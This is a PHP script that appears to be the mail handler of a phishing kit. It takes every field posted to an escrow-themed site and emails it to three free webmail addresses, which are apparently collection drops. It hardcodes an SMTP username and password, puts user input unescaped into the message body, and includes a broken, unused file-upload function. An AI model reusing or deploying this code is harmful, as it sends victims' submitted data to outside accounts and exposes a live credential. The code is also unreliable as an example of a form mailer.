<?php

use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\SMTP;
use PHPMailer\PHPMailer\Exception;

require './PHPMailer/src/Exception.php';
require './PHPMailer/src/PHPMailer.php';
require './PHPMailer/src/SMTP.php';


if(strtoupper($_SERVER['REQUEST_METHOD']) != "POST"){
    header("location: https://safeescrowpcn.com");
    die();
}

foreach($_POST as $n=>$v){
    $n = ucwords(str_replace("_"," ",$n));
    $msg .="<b>$n :</b> $v <br/>";
}


//Create an instance; passing `true` enables exceptions
$mail = new PHPMailer(true);

try {

    // Server settings
    // $mail->SMTPDebug = SMTP::DEBUG_SERVER;                     
    $mail->isSMTP(); 
    $mail->Host       = 'safeescrowpcn.com'; 
    $mail->SMTPAuth   = true;
    $mail->Username   = 'sent@safeescrowpcn.com';
    $mail->Password   = '8ZTBXay4?()9';
    $mail->SMTPSecure = PHPMailer::ENCRYPTION_SMTPS;
    $mail->Port = 465;

    //Recipients 
    $mail->setFrom('sent@safeescrowpcn.com', 'Safeescrowpcn');
    $mail->addAddress('u.demi@yahoo.com'); 
    $mail->addAddress('mattwaltresult@yandex.com'); 
    $mail->addAddress('usabenefits.ui@gmail.com'); 

    //Content
    $mail->isHTML(true);                                  
    $mail->Subject = 'New form - '.time();
    $mail->Body    = $msg;
    $mail->send();
    
    header("location: success.html");
    die();

} catch (Exception $e) {
    
    header("location: ./");
    // echo "Message could not be sent. Mailer Error: {$mail->ErrorInfo}";
}



function upload($name)
{
    if(getimagesize($_FILES[$name]["tmp_name"]))
    {
        //if(!file_exists($))
        $type = strtolower(pathinfo($name,PATHINFO_EXTENSION));
        $target_file = "./uploads/".md5(time()).".".$type;
        if (move_uploaded_file($_FILES[$name]["tmp_name"], $target_file)) {
            return $target_file;
        }
    }
    return null;
}